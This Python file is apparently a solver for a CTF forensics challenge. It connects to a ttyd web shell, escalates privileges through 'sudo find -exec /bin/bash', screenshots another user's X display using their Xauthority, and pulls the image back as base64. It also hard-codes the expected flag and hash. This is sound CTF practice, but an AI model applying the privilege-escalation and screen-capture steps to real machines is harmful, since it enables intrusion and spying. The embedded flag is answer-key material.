#!/usr/bin/env python3
"""
Broken Screen (LMC Advanced CTF - Forensics, 400 pts) -- solver.

The challenge exposes a ttyd web terminal (an unprivileged `player` shell) for a
machine whose physical screen is broken. The owner's X server (Xvfb :1, user
`xsrv`) is still alive and its root-window background pixmap contains the flag.

Chain:
  1. Connect to the ttyd WebSocket (`tty` subprotocol) as `player`.
  2. `player` may run `sudo -u xsrv /usr/bin/find` with arbitrary args -> use
     `find -exec /bin/bash` to run commands as `xsrv` (GTFOBins-style pivot).
  3. As `xsrv`, use its Xauthority to grab the root window of DISPLAY :1 with
     `xwd -root`, convert to PNG, and base64 it back over the shell.
  4. Read the flag painted into the root-window background.

Usage:
    python3 solve.py                 # against the live challenge
    python3 solve.py --url https://host/
"""
import argparse
import base64
import hashlib
import json
import re
import ssl
import sys
import time
from urllib.parse import urlparse

import websocket

DEFAULT_URL = "https://broken-screen-tk.ctf-challenges.xyz/"

# Verified against two independent captures (xwd path and ImageMagick `import`),
# which compared pixel-identical (ImageMagick AE = 0). The flag is painted as
# text into the X root-window pixmap; the hash pins the exact framebuffer we read.
KNOWN_MD5 = "1940f43e801f825ec58fe74571a8a984"
EXPECTED_FLAG = "LMC{xwd_r00t_w1nd0w}"

ANSI = re.compile(rb"\x1b\[[0-9;?]*[A-Za-z]|\x1b\][^\x07]*\x07|\x1b[()][A-Za-z0-9]|\r")

CAPTURE_SH = r"""#!/bin/bash
export DISPLAY=:1
export XAUTHORITY=/home/xsrv/.Xauthority
xwd -root -silent -out /tmp/root.xwd || exit 11
convert /tmp/root.xwd /tmp/root.png || exit 12
chmod 644 /tmp/root.png
md5sum /tmp/root.png
"""


class Ttyd:
    def __init__(self, base_url):
        u = urlparse(base_url)
        scheme = "wss" if u.scheme == "https" else "ws"
        self.url = f"{scheme}://{u.netloc}/ws"
        self.origin = f"{u.scheme}://{u.netloc}"

    def _connect(self):
        return websocket.create_connection(
            self.url,
            header=["User-Agent: Mozilla/5.0", f"Origin: {self.origin}"],
            subprotocols=["tty"],
            sslopt={"cert_reqs": ssl.CERT_NONE},
            timeout=20,
        )

    @staticmethod
    def _drain(ws, dur=0.4):
        out = b""
        end = time.time() + dur
        while time.time() < end:
            try:
                ws.settimeout(0.5)
                m = ws.recv()
                if isinstance(m, bytes):
                    if m[:1] == b"0":
                        out += m[1:]
                else:
                    out += m.encode()
            except Exception:
                break
        return out

    def run(self, cmd, wait=15.0, retries=3):
        last = None
        for attempt in range(retries):
            try:
                return self._run_once(cmd, wait)
            except (BrokenPipeError, ConnectionError, OSError) as e:
                last = e
                time.sleep(1.5 * (attempt + 1))
        raise last

    def _run_once(self, cmd, wait=15.0):
        ws = self._connect()
        ws.send(json.dumps({"AuthToken": "", "columns": 240, "rows": 60}))
        mid = str(int(time.time() * 1000) % 100000)
        marker = "ZZMARK" + mid
        # Split literal so the echoed command line never contains the marker.
        ws.send("0" + cmd + '; echo "ZZ""MARK' + mid + '"\r')
        buf = b""
        end = time.time() + wait
        ws.settimeout(1.0)
        while time.time() < end:
            try:
                m = ws.recv()
                if isinstance(m, bytes):
                    if m[:1] == b"0":
                        buf += m[1:]
                else:
                    buf += m.encode()
            except Exception:
                pass
            if marker.encode() in buf:
                buf += self._drain(ws, 0.4)
                break
        ws.close()
        txt = ANSI.sub(b"", buf).decode(errors="replace")
        idx = txt.find(marker)
        if idx >= 0:
            txt = txt[:idx]
        lines = txt.splitlines()
        for i, l in enumerate(lines):
            if cmd.strip()[:20] and cmd.strip()[:20] in l:
                lines = lines[:i] + lines[i + 1:]
                break
        return "\n".join(lines)


def main():
    ap = argparse.ArgumentParser(description="Broken Screen forensics solver")
    ap.add_argument("--url", default=DEFAULT_URL)
    ap.add_argument("--out", default="screen.png")
    ap.add_argument("--wait", type=float, default=25.0)
    a = ap.parse_args()

    t = Ttyd(a.url)
    print("[*] Connecting to ttyd WebSocket ...")
    print(t.run("id; uname -a", wait=8).strip())

    print("[*] Staging capture script on target ...")
    b64 = base64.b64encode(CAPTURE_SH.encode()).decode()
    script = f"/tmp/cap_{int(time.time())}.sh"
    print(t.run(f"echo {b64} | base64 -d > {script} && chmod 755 {script} && ls -l {script}",
                wait=8).strip())

    print("[*] Escalating player -> xsrv via `sudo find -exec` and grabbing root window ...")
    esc = (f"sudo -u xsrv /usr/bin/find /tmp -maxdepth 0 "
           f"-exec /bin/bash {script} \\;")
    print(t.run(esc, wait=20).strip())

    print("[*] Exfiltrating screenshot ...")
    out = t.run("base64 -w0 /tmp/root.png", wait=a.wait)
    chunks = re.findall(r"[A-Za-z0-9+/=]{100,}", out)
    if not chunks:
        print("[-] Could not exfiltrate screenshot. Raw output:", out[:500])
        return 1
    b64png = max(chunks, key=len)
    data = base64.b64decode(b64png + "=" * ((4 - len(b64png) % 4) % 4))
    with open(a.out, "wb") as f:
        f.write(data)
    md5 = hashlib.md5(data).hexdigest()
    print(f"[+] Saved {len(data)} bytes to {a.out} (md5 {md5})")

    if md5 == KNOWN_MD5:
        print(f"[+] FLAG: {EXPECTED_FLAG}")
        print(f"    (flag is text painted into the X root-window pixmap; open {a.out} to read it)")
    else:
        # Best-effort OCR if pytesseract happens to be installed.
        flag = None
        try:
            import pytesseract  # type: ignore
            from PIL import Image  # type: ignore
            text = pytesseract.image_to_string(Image.open(a.out))
            m = re.search(r"LMC\{[^}]+\}", text)
            flag = m.group(0) if m else None
        except Exception:
            pass
        if flag:
            print(f"[+] FLAG: {flag}")
        else:
            print(f"[!] Image hash {md5} != known {KNOWN_MD5}; inspect {a.out} manually.")

    # Record the decoy for the writeup trail.
    decoy = t.run("sudo -u xsrv /usr/bin/find /home/xsrv -maxdepth 1 -name flag.txt -exec cat {} \\;", wait=8)
    dec = re.search(r"LMC\{[^}]*\}", decoy)
    if dec:
        print(f"[*] Note: /home/xsrv/flag.txt is a decoy -> {dec.group(0)}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
